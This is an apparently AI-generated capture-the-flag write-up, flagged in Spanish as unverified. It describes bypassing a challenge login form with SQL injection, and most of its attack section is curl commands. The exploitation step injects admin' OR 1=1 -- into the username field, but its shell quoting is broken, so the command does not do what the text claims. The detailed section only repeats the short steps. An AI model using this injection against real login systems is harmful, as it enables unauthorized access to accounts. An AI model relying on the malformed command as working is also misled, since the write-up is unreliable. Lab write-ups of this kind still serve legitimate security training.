# Writeup: Hacker's Haven SQL Injection

> Generado automáticamente por IA — verificar antes de usar

## Vector de Ataque

The login form is vulnerable to SQL injection. By injecting malicious SQL code, an attacker can bypass the login system and gain access to the admin's account.

## Herramientas Necesarias

- `curl`

## Pasos

### Reconnaissance

Identify the login form and its endpoint.

```bash
curl -X GET http://target:80/login
```

### Exploitation

Inject malicious SQL code into the username field to bypass the login system.

```bash
curl -X POST -d 'username=admin' OR 1=1 --&password=anything' http://target:80/login
```

### Flag_capture

Access the admin's account and retrieve the flag.

```bash
curl -X GET http://target:80/admin
```

## Flag

`CTF{SQL_injection_is_so_ez}`

## Writeup Detallado

# Writeup: Hacker's Haven SQL Injection
## Introduction
The Hacker's Haven challenge is a web security challenge that involves exploiting a SQL injection vulnerability in a login form.
## Reconnaissance
The first step is to identify the login form and its endpoint. This can be done by sending a GET request to the `/login` endpoint.
## Exploitation
The next step is to inject malicious SQL code into the username field to bypass the login system. This can be done by sending a POST request to the `/login` endpoint with the malicious SQL code in the username field.
## Flag Capture
Finally, access the admin's account and retrieve the flag by sending a GET request to the `/admin` endpoint.

